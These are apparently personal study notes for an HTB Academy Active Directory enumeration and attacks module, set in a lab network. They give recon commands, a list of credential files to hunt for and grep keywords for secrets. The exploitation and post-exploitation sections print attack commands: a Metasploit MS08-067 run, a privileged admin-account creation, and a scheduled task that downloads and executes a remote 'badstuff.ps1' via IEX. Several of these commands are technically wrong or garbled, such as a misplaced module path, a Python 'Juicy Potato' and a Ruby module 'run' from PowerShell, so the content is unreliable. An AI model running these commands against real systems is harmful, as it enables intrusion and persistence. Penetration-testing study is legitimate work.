---
tags:
  - cpts
  - penetration-testing
  - active-directory-enumeration

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# HTB Academy: Active Directory Enumeration & Attacks

> **🎯 Objective:** Enumerate the Inlanefreight domain using a methodical approach, identifying hosts, services, and potential attack vectors.

---

## 📋 Overview

Starting phase of Active Directory penetration testing against the Inlanefreight domain. The test environment is set up with an internal network range `172.16.5.0/23`, and the initial reconnaissance begins without any domain credentials using a standard user account (htb-student).

### Key Concepts:
- **Passive Network Analysis**
- **Active Host Discovery**
- **Service Enumeration**
- **User Enumeration**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Start Wireshark GUI
sudo -E wireshark

# Command line alternative
sudo tcpdump -i ens224
```

**Key Findings:**
- ARP packets reveal active hosts: `172.16.5.5`, `172.16.5.25`, `172.16.5.50`, `172.16.5.100`, `172.16.5.125`
- MDNS queries reveal hostnames: `ACADEMY-EA-WEB01.local`

### Service-Specific Enumeration
```bash
# Quick ICMP sweep with summary
fping -asgq 172.16.5.0/23

# Detailed service and version detection
sudo nmap -v -A -iL hosts.txt -oN /home/htb-student/Documents/host-enum
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Legacy systems with outdated services (e.g., MS08-067, EternalBlue) | High impact due to ease of exploitation and potential for system instability | Critical |
| Unpatched services on critical hosts | Can lead to quick wins but may destabilize the network | High |

### Misconfiguration Checklist
- [ ] Legacy systems with outdated services (e.g., MS08-067, EternalBlue)
- [ ] Unpatched services on critical hosts

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Remote Exploits
```bash
# Example exploit command for MS08-067
msfconsole -q -x "use auxiliary/admin/smb/ms08_067_netapi; set RHOSTS 172.16.5.100; run"
```

### Attack Vector 2: Service Abuse
```bash
# Example exploit command for Juicy Potato
python3 juicy-potato.py -t \\172.16.5.5\c$\Windows\System32\netlogon.exe -u HTB_@cademy_stdnt! -p HTB_@cademy_stdnt!
```

### Attack Vector 3: Local Privilege Escalation
```bash
# Example exploit command for Windows Task Scheduler 0-day
powershell -c "Invoke-WebRequest https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/windows/local/task_scheduler.rb -OutFile task_scheduler.rb; .\task_scheduler.rb"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example commands for privilege escalation
whoami /all
net user HTB_@cademy_stdnt! password123 /add
net localgroup administrators HTB_@cademy_stdnt! /add
```

### Persistence & Lateral Movement
```bash
# Example commands for persistence and lateral movement
schtasks /create /tn "UpdateCheck" /tr "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://10.129.226.51:8000/badstuff.ps1')"
```

---

## 🗺️ Exam Mental Model

```text
Active Directory Enumeration -> Passive Reconnaissance -> Active Discovery -> Service Enumeration -> User Enumeration -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Active Directory Rule of Thumb
> Always document findings and use multiple tools to gather comprehensive information.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Passive network analysis (Wireshark, tcpdump) | Network traffic monitoring | Implement strict access controls and monitor for unusual activity |
| Active host discovery (fping) | ICMP response monitoring | Disable unnecessary services and limit open ports |
| Service enumeration (nmap) | Port scanning detection | Regularly patch systems and use intrusion detection/prevention systems |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use a methodical approach: Passive → Active → Targeted enumeration.
> 2. Document all findings for later analysis.
> 3. Utilize multiple tools to gather comprehensive information.
> 4. Be cautious with legacy systems but treat them as high-value targets.
> 5. User enumeration is critical before password attacks.

---

## 🔗 Related Topics

- [[Active Directory Privilege Escalation]]
- [[Service Enumeration Techniques]]
- [[User Enumeration Methods]]

---

## 🧪 Practice

- [ ] HTB Room: Inlanefreight
- [ ] CTF Challenge: Active Directory Reconnaissance
- [ ] Reproduce exploit manually without tools